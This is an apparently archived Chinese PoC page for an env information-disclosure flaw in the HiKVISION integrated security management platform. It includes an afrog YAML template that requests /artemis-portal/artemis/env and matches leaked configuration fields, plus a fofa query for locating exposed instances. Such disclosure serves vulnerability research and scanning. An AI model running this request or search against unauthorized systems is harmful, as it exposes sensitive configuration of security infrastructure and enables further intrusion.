---
title: 'hikvision-af-env-info-disclosure: HiKVISION 综合安防管理平台 env 信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: hikvision
product: HiKVISION
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-af-env-info-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/sLjt33Wi_MJHOGw4I_sbOmZ1F0V2fooa6ESaKN3VP9hz9HLPAtrN5Ot9SS8hTGlT4Rqzf49EF4SndnJTsVJKkxCs1cF00s2sECdsJOaBfu35nVMRgd2e2ln3GzSXoZEEtHNpq9P_a4CG301dGdGQUZlw9g
references:
- https://github.com/ibaiw/2023Hvv/blob/main/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20env%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2301_76225520/article/details/137702313
- https://www.saury.net/2759.html
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20env%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://cve.imfht.com/poc_detail/04e28bb05bed78b766ebdaa0ffef548cb9891788
- https://stack.chaitin.com/poc/detail/2973
- https://stack.chaitin.com/poc/detail/4285
- https://cn-sec.com/archives/2243689.html
- https://github.com/zan8in/pocwiki/blob/main/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
---

# hikvision-af-env-info-disclosure: HiKVISION 综合安防管理平台 env 信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sLjt33Wi_MJHOGw4I_sbOmZ1F0V2fooa6ESaKN3VP9hz9HLPAtrN5Ot9SS8hTGlT4Rqzf49EF4SndnJTsVJKkxCs1cF00s2sECdsJOaBfu35nVMRgd2e2ln3GzSXoZEEtHNpq9P_a4CG301dGdGQUZlw9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HiKVISION
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HIKVISION 综合安防管理平台存在信息泄漏漏洞，攻击者通过漏洞可以获取环境env等敏感消息进一步攻击fofa: app="HIKVISION-综合安防管理平台"

## PoC

```yaml
id: hikvision-af-env-info-disclosure

info:
  name: HiKVISION 综合安防管理平台 env 信息泄漏漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    HIKVISION 综合安防管理平台存在信息泄漏漏洞，攻击者通过漏洞可以获取环境env等敏感消息进一步攻击
    fofa: app="HIKVISION-综合安防管理平台"
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20综合安防管理平台%20env%20信息泄漏漏洞.html
  tags: hikvision,disclosure
  created: 2023/08/10

rules:
  r0:
    request:
      method: GET
      path: /artemis-portal/artemis/env
    expression: response.status == 200 && response.body.bcontains(b'"profiles":') && response.body.bcontains(b'"server.ports":')
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-af-env-info-disclosure-hikvision-综合安防管理平台-env-信息泄漏漏洞.yaml`](../../pocs/2025/2025_hikvision-af-env-info-disclosure-hikvision-综合安防管理平台-env-信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-af-env-info-disclosure.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20env%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2301_76225520/article/details/137702313
- https://www.saury.net/2759.html
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20env%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://cve.imfht.com/poc_detail/04e28bb05bed78b766ebdaa0ffef548cb9891788
- https://stack.chaitin.com/poc/detail/2973
- https://stack.chaitin.com/poc/detail/4285
- https://cn-sec.com/archives/2243689.html
- https://github.com/zan8in/pocwiki/blob/main/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
